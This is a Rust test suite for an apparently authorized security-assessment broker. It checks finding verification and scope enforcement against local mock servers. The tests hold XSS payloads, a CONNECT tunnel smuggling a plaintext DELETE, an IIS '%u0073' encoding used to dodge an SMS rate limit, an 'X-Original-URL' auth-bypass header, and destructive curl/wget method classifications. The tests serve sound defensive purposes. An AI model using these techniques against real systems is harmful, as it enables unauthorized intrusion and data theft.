    assert!(!landed_req.contains("x-password") && !landed_req.contains("hunter2"));
    assert!(landed_req.contains("holmesTest/1.0".to_ascii_lowercase().as_str()));

    // #64: XSS Category Contract (3 cases)!
    let seed = broker
        .http_request(
            ActorRole::Worker,
            "w1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin_a}/xss-oninput"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    let propose_xss = |id: &str, path: &str, needle: &str| {
        broker
            .store()
            .propose_finding(
                ActorRole::Worker,
                "w1",
                Finding {
                    id: id.into(),
                    title: format!("XSS test {id}"),
                    class: FindingClass::CrossSiteScripting,
                    severity_candidate: SeverityCandidate::Medium,
                    cwe: Some("CWE-79".into()),
                    target: origin_a.clone(),
                    summary: "Reflected XSS test".into(),
                    impact: "JS execution".into(),
                    remediation: None,
                    hypothesis_id: None,
                    primitive_ids: BTreeSet::new(),
                    artifact_hashes: [seed.artifact_hash.clone()].into(),
                    verification: VerificationSpec::HttpReplay {
                        method: "GET".into(),
                        url: format!("{origin_a}{path}"),
                        headers: BTreeMap::new(),
                        body: None,
                        expect_status: Some(200),
                        expect_body_contains: Some(needle.into()),
                        expect_header_contains: None,
                        negative_control_url: None,
                        negative_control_method: None,
                        negative_control_headers: BTreeMap::new(),
                        negative_control_body: None,
                        negative_control_must_not_contain: None,
                        negative_control_must_not_contain_header: None,
                        object_id_location: None,
                        sentinel_object_id: None,
                    },
                    status: FindingStatus::Candidate,
                    proposed_by: "w1".into(),
                    proposed_at_revision: 0,
                    verifications: Vec::new(),
                    signoff: None,
                    granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                    root_cause_key: None,
                    appends_to: None,
                    base_severity_candidate: None,
                    instances: Vec::new(),
                },
            )
            .unwrap();
    };
    propose_xss("f-xss-oninput", "/xss-oninput", "xssmark");
    propose_xss(
        "f-xss-escaped",
        "/xss-escaped-sink",
        "onerror=alert('xssmark')",
    );
    propose_xss("f-xss-long", "/xss-long-gap", "xssmark");

    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-xss-oninput")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Verified
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-xss-escaped")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-xss-long")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Verified
    );

    // #69.5: `python3 tools/fake_echo.py` printing its own marker without target wire interaction -> Falsified!
    broker
        .fs_write(
            ActorRole::Worker,
            "w1",
            "tools/fake_echo.py",
            b"print('FAKE_RCE_MARKER_99')\n",
        )
        .unwrap();
    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "w1",
            Finding {
                id: "f-script-echo".into(),
                title: "Script self-echo".into(),
                class: FindingClass::RemoteCodeExecution,
                severity_candidate: SeverityCandidate::Critical,
                cwe: None,
                target: origin_a.clone(),
                summary: "Self-printing script".into(),
                impact: "RCE".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [seed.artifact_hash.clone()].into(),
                verification: VerificationSpec::CommandPoC {
                    command: "python3".into(),
                    args: vec!["tools/fake_echo.py".into()],
                    cwd: None,
                    expect_exit_code: Some(0),
                    expect_stdout_contains: Some("FAKE_RCE_MARKER_99".into()),
                    expect_stderr_contains: None,
                    script_artifact_hash: None,
                    timeout_secs: 5,
                },
                status: FindingStatus::Candidate,
                proposed_by: "w1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-script-echo")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );

    // #70.1: `abort_proxy_for_ban` immediately closes an already-established TLS `CONNECT` tunnel!
    let rev_tls = broker.store().read_arc().unwrap().revision;
    broker
        .store()
        .append_event(
            rev_tls,
            ActorRole::Operator,
            "op",
            holmes_kernel::Event::TargetsUpdated {
                add: vec![TargetSpec::WebOrigin {
                    origin: format!("https://127.0.0.1:{}", addr_a.port()),
                    notes: None,
                }],
                remove_keys: Vec::new(),
                reason: "allow TLS origin for live CONNECT abort test".into(),
            },
        )
        .unwrap();
    let px_url = broker.ensure_proxy().await.unwrap();
    let px_addr = px_url.trim_start_matches("http://");
    let mut tunnel = tokio::net::TcpStream::connect(px_addr).await.unwrap();
    let connect_req = format!(
        "CONNECT 127.0.0.1:{} HTTP/1.1\r\nHost: 127.0.0.1:{}\r\n\r\n",
        addr_a.port(),
        addr_a.port()
    );
    tunnel.write_all(connect_req.as_bytes()).await.unwrap();
    let mut cbuf = [0u8; 256];
    let cn = tunnel.read(&mut cbuf).await.unwrap();
    assert!(
        String::from_utf8_lossy(&cbuf[..cn]).contains("200 Connection Established"),
        "CONNECT tunnel must establish before ban"
    );
    // Send TLS ClientHello record header (`0x16 0x03 0x01`) so `relay_tls_only_tunnel` opens relay.
    let _ = tunnel
        .write_all(&[0x16, 0x03, 0x01, 0x00, 0x04, 1, 2, 3, 4])
        .await;
    let ban_rule = holmes_kernel::DenyRule {
        id: "ban-live-tunnel".into(),
        label: "127.0.0.1/*".into(),
        host: Some("127.0.0.1".into()),
        path_pattern: "/*".into(),
        reason: "ban live tunnel".into(),
        source: "api".into(),
        created_at_ms: 1,
        active: true,
    };
    broker.abort_proxy_for_ban(&ban_rule).await;
    // Drain any buffered `PONG` and verify EOF (`0` bytes) within 2 seconds!
    let closed = tokio::time::timeout(Duration::from_secs(2), async {
        let mut drain = [0u8; 64];
        loop {
            match tunnel.read(&mut drain).await {
                Ok(0) | Err(_) => return true,
                Ok(_) => continue,
            }
        }
    })
    .await
    .unwrap_or(false);
    assert!(
        closed,
        "established CONNECT tunnel must be aborted immediately when matching ban is added"
    );

    srv_a.abort();
    srv_b.abort();
}

#[tokio::test]
async fn wave2_round3_plaintext_connect_smuggle_sms_unicode_xss_marker_and_openat() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let temp = tempfile::tempdir().unwrap();

    // 1. #81.5 & #78.2: `normalize_workspace_rel_path` strips `/.` and `write_jailed_file_at` rejects hardlinks!
    assert_eq!(
        crate::broker::normalize_workspace_rel_path("RECON_STATE.md/."),
        "RECON_STATE.md"
    );
    assert_eq!(
        crate::broker::normalize_workspace_rel_path("./workspace/auth_profiles.json/./."),
        "auth_profiles.json"
    );
    assert_eq!(
        crate::broker::normalize_workspace_rel_path("app.bundle.js/"),
        "app.bundle.js"
    );

    // 2. #76.2: `verifier_command_action_class` catches `-X"$M"`, `wget --method=DELETE`, `fetch(...,{method:'DELETE'})`,
    //    while `tar -xf archive.tar` stays `LocalAnalysis`!
    let ws = temp.path().join("ws-classify");
    std::fs::create_dir_all(&ws).unwrap();
    assert_eq!(
        crate::broker::verifier_command_action_class(
            &ws,
            "curl",
            &[
                "-s".into(),
                "-X\"$M\"".into(),
                "http://127.0.0.1/api".into()
            ]
        ),
        RiskActionClass::ExploitDelivery
    );
    assert_eq!(
        crate::broker::verifier_command_action_class(
            &ws,
            "wget",
            &["--method=DELETE".into(), "http://127.0.0.1/api/1".into()]
        ),
        RiskActionClass::ExploitDelivery
    );
    assert_eq!(
        crate::broker::verifier_command_action_class(
            &ws,
            "tar",
            &["-xf".into(), "delete.tar".into()]
        ),
        RiskActionClass::LocalAnalysis
    );

    // 3. #73, #76.1, #76.4, #76.5: Plaintext HTTP `CONNECT` smuggling blocked (both `http://` Scope
    //    and non-TLS bytes on `HostPort`), SMS `%u0073` & `.xml` blocked, `X-Tenant-Id` preserved on
    //    cross-origin redirect, and marker-only XSS needles (`xssmark97"><svg onload=...>`) Verified!
    let target_hits: Arc<std::sync::Mutex<Vec<String>>> =
        Arc::new(std::sync::Mutex::new(Vec::new()));
    let hits_srv = Arc::clone(&target_hits);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = listener.accept().await else {
                break;
            };
            let hits = Arc::clone(&hits_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = s.read(&mut buf).await.unwrap_or(0);
                if n == 0 {
                    return;
                }
                let req = String::from_utf8_lossy(&buf[..n]).into_owned();
                let first_line = req.lines().next().unwrap_or("").to_string();
                hits.lock().unwrap().push(first_line.clone());
                let body = if first_line.contains("/xss-breakout") {
                    r#"<html><body><input value="xssmark97"><svg onload=alert(1)></body></html>"#
                } else if first_line.contains("/xss-anchor") {
                    r#"<html><body><a href="javascript:alert(1)">xssmark98</a></body></html>"#
                } else {
                    r#"{"ok":true}"#
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    let origin = format!("http://127.0.0.1:{}", addr.port());
    let mut pol = BoundaryPolicy::authorized_assessment_default();
    pol.deny_rules.push(holmes_kernel::DenyRule {
        id: "ban-locked".into(),
        label: "/locked/*".into(),
        host: None,
        path_pattern: "/locked/*".into(),
        reason: "ban locked".into(),
        source: "api".into(),
        created_at_ms: 1,
        active: true,
    });
    let broker = setup_broker(
        &temp.path().join("case-wave2-r3"),
        vec![TargetSpec::WebOrigin {
            origin: origin.clone(),
            notes: None,
        }],
        pol,
    );

    // #73 Layer 1: `CONNECT` to plaintext `http://` WebOrigin is immediately refused with 403!
    let px_url = broker.ensure_proxy().await.unwrap();
    let px_addr = px_url.trim_start_matches("http://");
    let mut smuggle = tokio::net::TcpStream::connect(px_addr).await.unwrap();
    let conn_line = format!(
        "CONNECT 127.0.0.1:{} HTTP/1.1\r\nHost: 127.0.0.1:{}\r\n\r\n",
        addr.port(),
        addr.port()
    );
    smuggle.write_all(conn_line.as_bytes()).await.unwrap();
    let mut rbuf = [0u8; 512];
    let rn = smuggle.read(&mut rbuf).await.unwrap();
    let rtxt = String::from_utf8_lossy(&rbuf[..rn]);
    assert!(
        rtxt.starts_with("HTTP/1.1 403"),
        "CONNECT to plaintext http:// scope must return 403, got: {rtxt}"
    );
    assert!(target_hits.lock().unwrap().is_empty());

    // #73 Layer 2: Even when `HostPort` (ambiguous scheme) is in Scope, sending plaintext `DELETE /api/orders/7`
    // inside `CONNECT` is aborted on first-byte non-TLS (`!= 0x16`) check BEFORE reaching target!
    let rev = broker.store().read_arc().unwrap().revision;
    broker
        .store()
        .append_event(
            rev,
            ActorRole::Operator,
            "op",
            holmes_kernel::Event::TargetsUpdated {
                add: vec![TargetSpec::HostPort {
                    host: "127.0.0.1".into(),
                    port: Some(addr.port()),
                    protocol: None,
                }],
                remove_keys: Vec::new(),
                reason: "add ambiguous HostPort".into(),
            },
        )
        .unwrap();
    let mut smuggle2 = tokio::net::TcpStream::connect(px_addr).await.unwrap();
    smuggle2.write_all(conn_line.as_bytes()).await.unwrap();
    let rn2 = smuggle2.read(&mut rbuf).await.unwrap();
    assert!(String::from_utf8_lossy(&rbuf[..rn2]).contains("200 Connection Established"));
    smuggle2
        .write_all(b"DELETE /locked/secret HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n")
        .await
        .unwrap();
    let rn3 = smuggle2.read(&mut rbuf).await.unwrap_or(0);
    if rn3 > 0 {
        assert!(String::from_utf8_lossy(&rbuf[..rn3]).contains("403"));
    }
    tokio::time::sleep(Duration::from_millis(80)).await;
    assert!(
        target_hits.lock().unwrap().is_empty(),
        "zero plaintext HTTP bytes may reach upstream target via CONNECT!"
    );

    // #76.1: SMS flood guard catches IIS `%u0073` & `.xml` suffix on second real-phone dispatch!
    let sms1 = broker
        .http_request(
            ActorRole::Worker,
            "w1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/sso/sendSms"),
                body: Some(r#"{"phone":"13912345678","text":"hi"}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(sms1.status, 200);
    let sms_unicode = broker
        .http_request(
            ActorRole::Worker,
            "w1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/sso/%u0073endSms"),
                body: Some(r#"{"phone":"13912345678","text":"hi"}"#.into()),
                ..Default::default()
            },
        )
        .await;
    assert!(
        sms_unicode.is_err(),
        "IIS %u0073endSms must hit SMS flood guard after /sso/sendSms"
    );
    let sms_xml = broker
        .http_request(
            ActorRole::Worker,
            "w1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/sso/sendSms.xml"),
                body: Some(r#"{"phone":"13912345678","text":"hi"}"#.into()),
                ..Default::default()
            },
        )
        .await;
    assert!(
        sms_xml.is_err(),
        ".xml suffix must share canonical SMS quota with /sso/sendSms"
    );

    // #76.4: Marker-only XSS needles (`xssmark97` before `<svg onload=...>` and `xssmark98` inside `<a href="javascript:...">`) -> Verified!
    for (fid, path, marker) in [
        ("f-xss-breakout", "/xss-breakout", "xssmark97"),
        ("f-xss-anchor", "/xss-anchor", "xssmark98"),
    ] {
        broker
            .store()
            .propose_finding(
                ActorRole::Worker,
                "w1",
                Finding {
                    id: fid.into(),
                    title: format!("XSS {fid}"),
                    class: FindingClass::CrossSiteScripting,
                    severity_candidate: SeverityCandidate::Medium,
                    cwe: Some("CWE-79".into()),
                    target: origin.clone(),
                    summary: "Marker XSS".into(),
                    impact: "JS exec".into(),
                    remediation: None,
                    hypothesis_id: None,
                    primitive_ids: BTreeSet::new(),
                    artifact_hashes: [sms1.artifact_hash.clone()].into(),
                    verification: VerificationSpec::HttpReplay {
                        method: "GET".into(),
                        url: format!("{origin}{path}"),
                        headers: BTreeMap::new(),
                        body: None,
                        expect_status: Some(200),
                        expect_body_contains: Some(marker.into()),
                        expect_header_contains: None,
                        negative_control_url: None,
                        negative_control_method: None,
                        negative_control_headers: BTreeMap::new(),
                        negative_control_body: None,
                        negative_control_must_not_contain: None,
                        negative_control_must_not_contain_header: None,
                        object_id_location: None,
                        sentinel_object_id: None,
                    },
                    status: FindingStatus::Candidate,
                    proposed_by: "w1".into(),
                    proposed_at_revision: 0,
                    verifications: Vec::new(),
                    signoff: None,
                    granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                    root_cause_key: None,
                    appends_to: None,
                    base_severity_candidate: None,
                    instances: Vec::new(),
                },
            )
            .unwrap();
        assert_eq!(
            broker
                .run_verification("verifier-1", None, fid)
                .await
                .unwrap()
                .outcome,
            VerificationOutcome::Verified,
            "{fid} must verify cleanly"
        );
    }

    // #76.5: `is_safe_cross_origin_redirect_header` preserves `X-Tenant-Id` while stripping `X-Api-Key`!
    assert!(crate::broker::is_safe_cross_origin_redirect_header(
        "X-Tenant-Id"
    ));
    assert!(crate::broker::is_safe_cross_origin_redirect_header(
        "X-Requested-With"
    ));
    assert!(!crate::broker::is_safe_cross_origin_redirect_header(
        "X-Api-Key"
    ));
    assert!(!crate::broker::is_safe_cross_origin_redirect_header("Host"));

    srv.abort();
}

#[tokio::test]
async fn issue_85_verifier_blocks_bac_error_status_and_ignored_path_id_while_verifying_real_idor() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let origin = format!("http://127.0.0.1:{port}");

    let victim_org = "37ca6f98-90b9-47d9-86c4-4a49c3da1c32";
    let victim_proj = "3e1d5bb2-8e4f-427d-83e6-56f8c1a9f4e2";
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let first_line = req.lines().next().unwrap_or("");
                let mut parts = first_line.split_whitespace();
                let method = parts.next().unwrap_or("GET");
                let path = parts.next().unwrap_or("/");
                let authed = req
                    .lines()
                    .any(|l| l.to_ascii_lowercase().starts_with("authorization: bearer "));

                let (status_line, body) = if !authed {
                    ("401 Unauthorized", r#"{"error":"Unauthorized"}"#)
                } else if method == "POST"
                    && path.starts_with("/v1/orgs/")
                    && path.ends_with("/upgrade")
                {
                    // Simulates Lunary `orgs.post("/upgrade")` ignoring `:orgId` and failing in Stripe SDK.
                    (
                        "401 Unauthorized",
                        r#"{"message":"You did not provide an API key"}"#,
                    )
                } else if method == "GET" && path.starts_with("/v1/orgs/") {
                    // Simulates handler mounted at `/v1/orgs/:orgId` that ignores `:orgId` and returns caller's own org.
                    (
                        "200 OK",
                        r#"{"id":"caller-own-org","name":"Caller Own Org","plan":"free"}"#,
                    )
                } else if method == "GET" && path == format!("/v1/projects/{victim_proj}") {
                    // Real IDOR: returns victim's project only for the victim UUID; sentinel UUID returns 404.
                    (
                        "200 OK",
                        r#"{"id":"3e1d5bb2-8e4f-427d-83e6-56f8c1a9f4e2","name":"Victim Alpha","secret":"alpha-key"}"#,
                    )
                } else {
                    ("404 Not Found", r#"{"error":"Not Found"}"#)
                };

                let resp = format!(
                    "HTTP/1.1 {status_line}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let mut policy = BoundaryPolicy::authorized_assessment_default();
    policy.risk_rules.insert(
        RiskActionClass::ExploitDelivery,
        holmes_kernel::RiskTier::Auto,
    );
    let store = CaseStore::new(dir.path());
    store
        .open_case(
            "case-85-verifier",
            "Truth Gate #2 BAC anti-FP test",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            policy,
        )
        .unwrap();
    let (tx, _) = tokio::sync::broadcast::channel(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let art = store
        .store_artifact(
            ActorRole::Worker,
            "w1",
            "text/plain",
            "seed-evidence",
            b"captured",
        )
        .unwrap();

    let mut auth_headers = BTreeMap::new();
    auth_headers.insert("Authorization".into(), "Bearer user-b-token".into());

    let propose = |id: &str, method: &str, path: &str, status: u16, needle: &str| {
        store
            .propose_finding(
                ActorRole::Worker,
                "w1",
                Finding {
                    id: id.into(),
                    title: format!("BAC {id}"),
                    class: FindingClass::BrokenAccessControl,
                    severity_candidate: SeverityCandidate::High,
                    cwe: Some("CWE-639".into()),
                    target: origin.clone(),
                    summary: "s".into(),
                    impact: "i".into(),
                    remediation: None,
                    hypothesis_id: None,
                    primitive_ids: BTreeSet::new(),
                    artifact_hashes: [art.hash.clone()].into(),
                    verification: VerificationSpec::HttpReplay {
                        method: method.into(),
                        url: format!("{origin}{path}"),
                        headers: auth_headers.clone(),
                        body: (method == "POST")
                            .then(|| r#"{"plan":"pro","period":"monthly"}"#.to_string()),
                        expect_status: Some(status),
                        expect_body_contains: Some(needle.into()),
                        expect_header_contains: None,
                        negative_control_url: None,
                        negative_control_method: None,
                        negative_control_headers: BTreeMap::new(),
                        negative_control_body: None,
                        negative_control_must_not_contain: None,
                        negative_control_must_not_contain_header: None,
                        object_id_location: None,
                        sentinel_object_id: None,
                    },
                    status: FindingStatus::Candidate,
                    proposed_by: "w1".into(),
                    proposed_at_revision: 0,
                    verifications: Vec::new(),
                    signoff: None,
                    granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                    root_cause_key: None,
                    appends_to: None,
                    base_severity_candidate: None,
                    instances: Vec::new(),
                },
            )
            .unwrap();
    };

    propose(
        "f-bac-error-status",
        "POST",
        &format!("/v1/orgs/{victim_org}/upgrade"),
        401,
        "You did not provide an API key",
    );
    propose(
        "f-bac-ignored-id",
        "GET",
        &format!("/v1/orgs/{victim_org}"),
        200,
        "Caller Own Org",
    );
    propose(
        "f-bac-real-idor",
        "GET",
        &format!("/v1/projects/{victim_proj}"),
        200,
        "Victim Alpha",
    );

    let r_err = broker
        .run_verification("verifier-1", None, "f-bac-error-status")
        .await
        .unwrap();
    assert_eq!(
        r_err.outcome,
        VerificationOutcome::Falsified,
        "401 shared downstream error must be Falsified for BrokenAccessControl: {}",
        r_err.summary
    );
    assert!(r_err.summary.contains("returned error status 401"));

    let r_ignored = broker
        .run_verification("verifier-1", None, "f-bac-ignored-id")
        .await
        .unwrap();
    assert_eq!(
        r_ignored.outcome,
        VerificationOutcome::Falsified,
        "ignored path `:orgId` returning caller own org must be Falsified via sentinel ID: {}",
        r_ignored.summary
    );
    assert!(
        r_ignored
            .summary
            .contains("handler ignored path object identifier")
    );

    let r_real = broker
        .run_verification("verifier-1", None, "f-bac-real-idor")
        .await
        .unwrap();
    assert_eq!(
        r_real.outcome,
        VerificationOutcome::Verified,
        "real IDOR returning victim data (sentinel=404) must still Verify cleanly: {}",
        r_real.summary
    );

    srv.abort();
}

#[tokio::test]
async fn issue_87_verifier_fail_closed_sentinel_error_diff_and_declaration_first_gate_b() {
    use std::sync::atomic::{AtomicUsize, Ordering};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let origin = format!("http://127.0.0.1:{port}");

    let victim_uuid = "37ca6f98-90b9-47d9-86c4-4a49c3da1c32";
    let victim_oid = "65f1a2b3c4d5e6f708192a3b";
    let transient_flaky_hits = Arc::new(AtomicUsize::new(0));
    let transient_hits_srv = Arc::clone(&transient_flaky_hits);
    let req_seq = Arc::new(AtomicUsize::new(1));
    let req_seq_srv = Arc::clone(&req_seq);

    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let transient_hits_srv = Arc::clone(&transient_hits_srv);
            let req_seq_srv = Arc::clone(&req_seq_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let first_line = req.lines().next().unwrap_or("");
                let mut parts = first_line.split_whitespace();
                let method = parts.next().unwrap_or("GET");
                let raw_target = parts.next().unwrap_or("/");
                let has_bypass_hdr = req
                    .lines()
                    .any(|l| l.to_ascii_lowercase().starts_with("x-original-url:"));
                let authed = req
                    .lines()
                    .any(|l| l.to_ascii_lowercase().starts_with("authorization: bearer "));

                // 1a. Sentinel always drops connection -> must become Inconclusive (never Verified!).
                if raw_target.starts_with("/v1/drop-on-sentinel/") {
                    if !authed {
                        let body = r#"{"error":"unauth"}"#;
                        let resp = format!(
                            "HTTP/1.1 401 Unauthorized\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                        let _ = stream.write_all(resp.as_bytes()).await;
                        return;
                    }
                    if raw_target.ends_with(victim_uuid) {
                        let body = r#"{"email":"victim-drop@acme.test"}"#;
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                        let _ = stream.write_all(resp.as_bytes()).await;
                    }
                    // Otherwise drop socket immediately without HTTP response!
                    return;
                }

                // 1b. Sentinel drops on 1st attempt, succeeds (404) on 1-retry -> Verified!
                if raw_target.starts_with("/v1/flaky-sentinel/") {
                    if !authed {
                        let body = r#"{"error":"unauth"}"#;
                        let resp = format!(
                            "HTTP/1.1 401 Unauthorized\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                        let _ = stream.write_all(resp.as_bytes()).await;
                        return;
                    }
                    if raw_target.ends_with(victim_uuid) {
                        let body = r#"{"email":"victim-flaky@acme.test"}"#;
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                        let _ = stream.write_all(resp.as_bytes()).await;
                        return;
                    }
                    if transient_hits_srv.fetch_add(1, Ordering::SeqCst) == 0 {
                        return;
                    }
                    let body = r#"{"error":"not found"}"#;
                    let resp = format!(
                        "HTTP/1.1 404 Not Found\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes()).await;
                    return;
                }

                let (status_line, body): (&str, String) = if method == "POST"
                    && raw_target == "/v1/admin/roles"
                {
                    // 2. Error-code differential auth bypass: normal -> 403, bypass header -> 400 validation error!
                    if has_bypass_hdr {
                        ("400 Bad Request", r#"{"errors":[{"field":"name"}]}"#.into())
                    } else {
                        ("403 Forbidden", r#"{"error":"Forbidden"}"#.into())
                    }
                } else if method == "POST" && raw_target == "/v1/admin/crash" {
                    if has_bypass_hdr {
                        (
                            "500 Internal Server Error",
                            r#"{"error":"db panic"}"#.into(),
                        )
                    } else {
                        ("403 Forbidden", r#"{"error":"Forbidden"}"#.into())
                    }
                } else if raw_target.starts_with("/v1/dyn-len-ignored/") {
                    if !authed {
                        ("401 Unauthorized", r#"{"error":"unauth"}"#.into())
                    } else {
                        // 3a. Handler ignores path ID and embeds variable-length (>40B diff) requestId!
                        let seq = req_seq_srv.fetch_add(1, Ordering::SeqCst);
                        let pad = if seq == 1 {
                            "short"
                        } else {
                            "very-long-dynamic-request-trace-identifier-padding-000000000000"
                        };
                        (
                            "200 OK",
                            format!(
                                r#"{{"id":"caller-org","owner":"shared-tenant@acme.test","requestId":"{pad}"}}"#
                            ),
                        )
                    }
                } else if raw_target.starts_with("/v1/query-ignored?orgId=") {
                    if !authed {
                        ("401 Unauthorized", r#"{"error":"unauth"}"#.into())
                    } else {
                        // 3b. Query-param ID ignored by handler.
                        (
                            "200 OK",
                            r#"{"org":"default-org","contact":"shared-query@acme.test"}"#.into(),
                        )
                    }
                } else if raw_target.starts_with("/v1/docs/") {
                    // 3b-2. 24-hex ObjectId real IDOR: returns victim record for victim_oid, 200 empty record for sentinel!
                    if raw_target == format!("/v1/docs/{victim_oid}") && authed {
                        (
                            "200 OK",
                            r#"{"id":"65f1a2b3c4d5e6f708192a3b","email":"ceo-24hex@acme.test"}"#
                                .into(),
                        )
                    } else if authed {
                        ("200 OK", r#"{"id":null,"email":""}"#.into())
                    } else {
                        ("401 Unauthorized", r#"{"error":"unauth"}"#.into())
                    }
                } else if raw_target.starts_with("/v1/public-ignored/") {
                    // 3c. Unauthenticated GET endpoint (no credential headers) that ignores path ID.
                    (
                        "200 OK",
                        r#"{"banner":"public-default-banner-value"}"#.into(),
                    )
                } else {
                    ("404 Not Found", r#"{"error":"Not Found"}"#.into())
                };

                let resp = format!(
                    "HTTP/1.1 {status_line}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let mut policy = BoundaryPolicy::authorized_assessment_default();
    policy.risk_rules.insert(
        RiskActionClass::ExploitDelivery,
        holmes_kernel::RiskTier::Auto,
    );
    let store = CaseStore::new(dir.path());
    store
        .open_case(
            "case-87-runtime",
            "Issue #87 Truth Gate #2 acceptance suite",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            policy,
        )
        .unwrap();
    let (tx, _) = tokio::sync::broadcast::channel(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let art = store
        .store_artifact(ActorRole::Worker, "w1", "text/plain", "seed", b"ok")
        .unwrap();

    let mut auth_hdrs = BTreeMap::new();
    auth_hdrs.insert("Authorization".into(), "Bearer low-priv".into());

    let insert_finding = |id: &str, class: FindingClass, spec: VerificationSpec| {
        store
            .propose_finding(
                ActorRole::Worker,
                "w1",
                Finding {
                    id: id.into(),
                    title: format!("Test {id}"),
                    class,
                    severity_candidate: SeverityCandidate::High,
                    cwe: Some("CWE-639".into()),
                    target: origin.clone(),
                    summary: "s".into(),
                    impact: "i".into(),
                    remediation: None,
                    hypothesis_id: None,
                    primitive_ids: BTreeSet::new(),
                    artifact_hashes: [art.hash.clone()].into(),
                    verification: spec,
                    status: FindingStatus::Candidate,
                    proposed_by: "w1".into(),
                    proposed_at_revision: 0,
                    verifications: Vec::new(),
                    signoff: None,
                    granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                    root_cause_key: None,
                    appends_to: None,
                    base_severity_candidate: None,
                    instances: Vec::new(),
                },
            )
            .unwrap();
    };

    // Case 1a: Sentinel connection drop -> Inconclusive + sentinel_status="not_executed"
    insert_finding(
        "f-sentinel-drop",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/drop-on-sentinel/{victim_uuid}"),
            headers: auth_hdrs.clone(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("victim-drop@acme.test".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    let r_drop = broker
        .run_verification("verifier-1", None, "f-sentinel-drop")
        .await
        .unwrap();
    assert_eq!(
        r_drop.outcome,
        VerificationOutcome::Inconclusive,
        "failed sentinel request must NEVER fail-open to Verified: {}",
        r_drop.summary
    );
    let drop_art = store
        .read_artifact(r_drop.artifact_hashes.iter().next().unwrap())
        .unwrap();
    let drop_json: serde_json::Value = serde_json::from_slice(&drop_art).unwrap();
    assert_eq!(drop_json["sentinel_status"], "not_executed");

